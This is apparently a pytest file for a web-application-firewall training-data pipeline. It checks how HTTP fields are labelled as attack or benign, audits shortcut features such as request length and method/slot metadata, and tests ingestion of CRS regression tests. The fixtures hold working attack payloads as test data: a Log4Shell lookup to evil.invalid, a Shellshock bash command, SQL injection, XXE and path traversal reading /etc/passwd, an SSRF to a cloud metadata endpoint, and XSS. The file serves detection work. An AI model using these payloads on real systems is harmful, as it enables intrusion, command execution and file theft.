"""Tests for v1.2 ML data purification: field-level attack attribution, cross-label refinement,
boilerplate UA/Referer exclusion, and length-shortcut audit.
"""

from pathlib import Path
import json
import shutil
import yaml

from wafi_datasets.core.registry import load_registry
from wafi_datasets.core.taxonomy import (
    benign_value_skeleton,
    has_fallback_attack_operator,
    is_plain_external_url_or_path,
    refine_field_langs,
    value_has_strong_attack_construct,
)
from wafi_datasets.pipeline.ingest import run_ingest
from wafi_datasets.pipeline.ml_export import _balance_train_slots, _compute_length_auc, _compute_meta_auc, run_ml_export
from wafi_datasets.pipeline.split import run_split


def test_field_level_attribution_rejects_boilerplate_ua_and_referer():
    # Plain browser User-Agent & normal Referer inside an attack request MUST NOT be labeled attack!
    assert (
        value_has_strong_attack_construct(
            "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.372",
            surface="header",
            param_key="user-agent",
        )
        is False
    )
    assert (
        value_has_strong_attack_construct(
            "https://portal.finance-analytics.co/reports",
            surface="header",
            param_key="referer",
        )
        is False
    )
    assert (
        value_has_strong_attack_construct(
            "g.a000yQhGY0VoMOyczkohxP5V-BmARmxOUk2ao5VK_euJnz5pyAvT7ev3PyRZ",
            surface="cookie",
            param_key="SID",
        )
        is False
    )

    # Real attacks in UA / Referer / Cookie / Query MUST be attributed as attack!
    assert (
        value_has_strong_attack_construct(
            "${jndi:ldap://evil.invalid/a}",
            surface="header",
            param_key="user-agent",
        )
        is True
    )
    assert (
        value_has_strong_attack_construct(
            "() { :; }; /bin/bash -c 'id'",
            surface="header",
            param_key="user-agent",
        )
        is True
    )
    assert (
        value_has_strong_attack_construct(
            "1'%20UNION%20SELECT%201,version()--",
            surface="query",
            param_key="id",
        )
        is True
    )


def test_refine_field_langs_fixes_xxe_mislabeled_as_ssrf():
    xxe = '%3ckgl%20xmlns%3axi%3d%22http%3a%2f%2fwww.w3.org%2f2001%2fXInclude%22%3e%3cxi%3ainclude%20href%3d%22file:///etc/passwd%22/%3e'
    assert refine_field_langs(xxe, ["ssrf"]) == ["xml"]
    assert refine_field_langs("${jndi:ldap://x.invalid/a}", ["shell"]) == ["lookup"]
    assert refine_field_langs("1' OR 1=1--", ["sql"]) == ["sql"]


def test_length_shortcut_auc_detects_skew_and_rewards_balance():
    skewed = [{"label": 1, "value": "x" * 30} for _ in range(50)] + [
        {"label": 0, "value": "y" * 500} for _ in range(50)
    ]
    assert _compute_length_auc(skewed) == 1.0

    balanced = [{"label": 1, "value": "x" * (50 + i)} for i in range(50)] + [
        {"label": 0, "value": "y" * (50 + i)} for i in range(50)
    ]
    assert _compute_length_auc(balanced) == 0.5


def test_exact_dyadic_slot_balancing_yields_050_auc_on_any_skewed_holdout():
    """Verify P(attack | method, surface) is bit-for-bit uniform on train so ROC-AUC == 0.50 on ANY holdout."""
    import random

    attacks = []
    for i in range(600):
        slot = ("GET", "uri_path") if i < 400 else (("GET", "query") if i < 550 else ("POST", "body_arg"))
        attacks.append(
            {
                "record_id": f"a{i}",
                "method": slot[0],
                "surface": slot[1],
                "param_key": "q",
                "value": f"1' OR {i}={i}--",
                "model_input": f"[SLOT:{slot[1].upper()}] [METHOD:{slot[0]}] 1' OR {i}={i}--",
                "label": 1,
                "is_augmented": False,
                "sample_weight": 1.0,
                "source": "synth",
            }
        )
    # Include 2 orphan attacks in an attack-only slot
    attacks.append(
        {
            "record_id": "a_orphan",
            "method": "OPTIONS",
            "surface": "raw_body",
            "param_key": "b",
            "value": "1' UNION SELECT 1--",
            "model_input": "[SLOT:RAW_BODY] [METHOD:OPTIONS] 1' UNION SELECT 1--",
            "label": 1,
            "is_augmented": False,
            "sample_weight": 1.0,
            "source": "synth",
        }
    )

    hard_ben = []
    easy_ben = []
    for i in range(1200):
        slot = ("GET", "cookie") if i < 500 else (("POST", "body_arg") if i < 900 else ("GET", "uri_path") if i < 1050 else ("GET", "query"))
        row = {
            "record_id": f"b{i}",
            "method": slot[0],
            "surface": slot[1],
            "param_key": "c",
            "value": f"normal value {i}",
            "model_input": f"[SLOT:{slot[1].upper()}] [METHOD:{slot[0]}] normal value {i}",
            "label": 0,
            "is_augmented": False,
            "sample_weight": 1.0,
            "source": "synth",
        }
        (hard_ben if i % 2 == 0 else easy_ben).append(row)

    ba, bh, be = _balance_train_slots(
        attacks,
        hard_ben,
        easy_ben,
        target_hb=700,
        target_eb=400,
        include_param_key=False,
        w_atk_aug=0.85,
        rng=random.Random(20261230),
    )
    train_rows = ba + bh + be
    assert len(ba) > 200 and len(bh) + len(be) > 300

    # Construct an adversarially skewed holdout (100% attacks in GET/uri_path, 100% benign in GET/cookie)
    skewed_holdout = (
        [{"method": "GET", "surface": "uri_path", "label": 1} for _ in range(300)]
        + [{"method": "GET", "surface": "query", "label": 1} for _ in range(150)]
        + [{"method": "GET", "surface": "cookie", "label": 0} for _ in range(300)]
        + [{"method": "POST", "surface": "body_arg", "label": 0} for _ in range(150)]
    )
    auc = _compute_meta_auc(train_rows, skewed_holdout, lambda r: (r["method"], r["surface"]))
    assert auc == 0.5, f"Expected exact 0.5000 metadata AUC under adversarial holdout, got {auc}"


def test_ml_shortcut_audit_passes_under_multiple_salts(tmp_path: Path):
    """Issue #2 acceptance gate: full ingest -> split -> export-ml passes shortcut_audit under 2+ distinct salts."""
    real_cfg = load_registry()
    raw_root = tmp_path / "raw"
    raw_root.mkdir()

    # Build a skewed-slot corpus large enough (>200 holdout & val rows!) to trigger the real AUC gates
    records = []
    for i in range(450):
        # Skew attacks heavily toward GET/uri_path & GET/query
        if i % 3 == 0:
            method, uri, body = "GET", f"/vuln/item_{i}/../../../etc/passwd", ""
            cls = "lfi"
        elif i % 3 == 1:
            method, uri, body = "GET", f"/search?q=1'%20UNION%20SELECT%20{i},version()--", ""
            cls = "sqli"
        else:
            method, uri, body = "POST", "/api/submit", f"comment=<script>alert({i})</script>"
            cls = "xss"
        records.append(
            {
                "id": f"atk_{i}",
                "label": "attack",
                "attack_class": cls,
                "method": method,
                "uri": uri,
                "headers": [["Host", f"app{i % 20}.example"], ["Content-Type", "application/x-www-form-urlencoded"]],
                "body": body,
                "group_id": f"grp_atk_{i}",
            }
        )
    for i in range(750):
        # Skew benign heavily toward GET/cookie, POST/body_arg, and GET/header with varied realistic lengths & words
        tok = f"{chr(97 + (i % 26))}{chr(97 + ((i // 26) % 26))}{chr(97 + ((i // 7) % 26))}"
        pad = (f" {tok} overview release notes section" * ((i % 8) + 1))[: (i % 7) * 45]
        if i % 3 == 0:
            method, uri, body = "GET", f"/home/page_{i}?tab=select+{tok}+news+from+archive+{i}" + pad.replace(" ", "+"), ""
            hdrs = [["Host", f"site{i % 25}.example"], ["Cookie", f"prefs=theme='{tok}'&id={i}&note={pad.replace(' ', '+')}; _ga=GA1.2.{i}.1735689600"]]
        elif i % 3 == 1:
            method, uri, body = "POST", "/forum/post", f"text=O'Brien+wrote+{tok}+about+select+from+table+{i}+<b>ok</b>+" + pad.replace(" ", "+")
            hdrs = [["Host", f"site{i % 25}.example"], ["Content-Type", "application/x-www-form-urlencoded"]]
        else:
            method, uri, body = "GET", f"/docs/guide_{i}?q=item+{tok}+{i}+" + pad.replace(" ", "+"), ""
            hdrs = [["Host", f"site{i % 25}.example"], ["User-Agent", f"DocReader-{tok}/1.{i} (custom 'check'{pad[:60]})"]]
        records.append(
            {
                "id": f"ben_{i}",
                "label": "benign",
                "attack_class": "benign",
                "method": method,
                "uri": uri,
                "headers": hdrs,
                "body": body,
                "group_id": f"grp_ben_{i}",
            }
        )
    (raw_root / "skewed_http.jsonl").write_text("\n".join(json.dumps(r) for r in records) + "\n", "utf-8")

    for salt in ("wafi-split-v2", "wafi-split-salt-invariance-check"):
        repo_dir = tmp_path / f"repo_{salt}"
        data_root = tmp_path / f"data_{salt}"
        (repo_dir / "registry").mkdir(parents=True)
        (repo_dir / "schemas").mkdir(parents=True)
        (repo_dir / "manifests").mkdir(parents=True)
        for p in (real_cfg.repo_root / "schemas").glob("*.json"):
            (repo_dir / "schemas" / p.name).write_text(p.read_text("utf-8"), "utf-8")
        shutil.copytree(real_cfg.repo_root / "registry" / "exams", repo_dir / "registry" / "exams")
        for fn in ("taxonomy.yaml", "ml_profiles.yaml"):
            (repo_dir / "registry" / fn).write_text((real_cfg.repo_root / "registry" / fn).read_text("utf-8"), "utf-8")
        guard = json.loads((real_cfg.repo_root / "manifests" / "holdout_guard.json").read_text("utf-8"))
        guard["split_salt"] = salt
        (repo_dir / "manifests" / "holdout_guard.json").write_text(json.dumps(guard, indent=2), "utf-8")
        (repo_dir / "registry" / "sources.yaml").write_text(
            yaml.safe_dump(
                {
                    "defaults": {
                        "raw_root": str(raw_root),
                        "data_root": str(data_root),
                        "split_salt": salt,
                        "holdout_ratio": 0.25,
                        "val_ratio_of_dev": 0.20,
                    },
                    "sources": {
                        "skewed_http": {
                            "enabled": True,
                            "track": "lakehouse",
                            "adapter": "generic_jsonl",
                            "path": "skewed_http.jsonl",
                            "license": "MIT",
                            "options": {"group_column": "group_id"},
                            "split": {"strategy": "stratified_group"},
                        }
                    },
                }
            ),
            "utf-8",
        )
        cfg = load_registry(repo_root=repo_dir)
        run_ingest(cfg, force=True)
        run_split(cfg)
        ml = run_ml_export(cfg, profile_name="semantic_cascade_v1")
        audit = json.loads((data_root / "03_ml" / "semantic_cascade_v1" / "shortcut_audit.json").read_text("utf-8"))
        assert ml["splits"]["locked_holdout"]["total_rows"] >= 200
        assert audit["passed"] is True, f"Failed under salt={salt}: {audit}"
        assert audit["metadata_auc_slot_method_only"] <= 0.60
        assert audit["metadata_auc_slot_method_val"] <= 0.60
        assert audit["train_max_slot_rate_deviation"] == 0.0


def test_crs_regression_skips_rule_narrowing_exploit_negative_tests(tmp_path: Path):
    """Ensure CRS `no_expect_ids` tests carrying real RCE/SQLi exploits are never labeled benign."""
    from wafi_datasets.adapters.crs_regression import CrsRegressionAdapter
    from wafi_datasets.adapters.base import IngestContext
    from wafi_datasets.core.models import SourceSpec

    crs_dir = tmp_path / "REQUEST-932-APPLICATION-ATTACK-RCE"
    crs_dir.mkdir(parents=True)
    (crs_dir / "932230.yaml").write_text(
        yaml.safe_dump(
            {
                "rule_id": 932230,
                "tests": [
                    {
                        "test_id": 1,
                        "desc": "System Command Injection (932230) from old modsec regressions",
                        "stages": [
                            {
                                "input": {
                                    "method": "POST",
                                    "uri": "/post",
                                    "headers": {"Host": "localhost"},
                                    "data": "arg=() { :;}; /bin/bash -c 'id'",
                                },
                                "output": {"log": {"no_expect_ids": [932230]}},
                            }
                        ],
                    },
                    {
                        "test_id": 2,
                        "desc": "False positive test: ordinary markdown paragraph",
                        "stages": [
                            {
                                "input": {
                                    "method": "POST",
                                    "uri": "/post",
                                    "headers": {"Host": "localhost"},
                                    "data": "comment=Hello+world+release+notes+for+Q4",
                                },
                                "output": {"log": {"no_expect_ids": [932230]}},
                            }
                        ],
                    },
                ],
            }
        ),
        "utf-8",
    )
    spec = SourceSpec(
        name="crs_regression",
        enabled=True,
        track="lakehouse",
        adapter="crs_regression",
        path=str(tmp_path),
        license="Apache-2.0",
        description="test CRS regression adapter",
    )
    out_zst = tmp_path / "out.jsonl.zst"
    q_zst = tmp_path / "q.jsonl.zst"
    from wafi_datasets.core.io_zstd import ZstdJsonlWriter, iter_jsonl_zst
    from wafi_datasets.core.taxonomy import TaxonomyResolver

    real_cfg = load_registry()
    with ZstdJsonlWriter(out_zst) as ow, ZstdJsonlWriter(q_zst) as qw:
        ctx = IngestContext(
            spec=spec,
            raw_root=tmp_path,
            out_writer=ow,
            quar_writer=qw,
            taxonomy=TaxonomyResolver(real_cfg.taxonomy),
        )
        CrsRegressionAdapter().ingest(tmp_path, ctx)
    recs = list(iter_jsonl_zst(out_zst))
    assert len(recs) == 1
    assert recs[0]["label"] == "benign"
    assert "release+notes" in recs[0]["body"]


def test_v2_1_benign_skeleton_and_plain_url_fallback_purification():
    # 1. Repeated telemetry YQL & localhost WS ports collapse to one skeleton so val 0.1% threshold isn't hijacked
    s1 = benign_value_skeleton("select%20*%20from%20x%20where%20a%20%3D%20'%7B%22bp%22%3A%7B%22_a1s%22%3A%22d%3DAQABBFUzjWYCEDLPXTNwNtHFzhasMyhVB3AFEgEBAQ%22%7D%7D'")
    s2 = benign_value_skeleton("select%20*%20from%20x%20where%20a%20%3D%20'%7B%22bp%22%3A%7B%22_a1s%22%3A%22d%3DZZZZZZZZZZZ1234567890ABCDEFGHIJKLMNOP%22%7D%7D'")
    assert s1 == s2
    assert benign_value_skeleton("wss://127.0.0.1:5900/") == benign_value_skeleton("wss://127.0.0.1:63333/")

    # 2. Plain public URLs and relative paths MUST NOT trigger fallback attack attribution!
    assert is_plain_external_url_or_path("https%3A%2F%2Fpicturesofmen.bestsexyblog.com") is True
    assert is_plain_external_url_or_path("%2Fphoto%2F%3Ffbid%3D1278159210986364%26set%3Decnf.100064523511007") is True
    assert is_plain_external_url_or_path("https://policies.google.com/") is True
    assert has_fallback_attack_operator("https%3A%2F%2Fpicturesofmen.bestsexyblog.com") is False
    assert has_fallback_attack_operator("%2Fphoto%2F%3Ffbid%3D1278159210986364") is False

    # 3. Genuine SSRF / LFI / Unicode-escaped SSTI MUST still pass!
    assert is_plain_external_url_or_path("http://169.254.169.254/latest/meta-data") is False
    assert is_plain_external_url_or_path("/../../etc/passwd") is False
    assert has_fallback_attack_operator('{"instruction":"\\u007b\\u007b7*7\\u007d\\u007d"}') is True


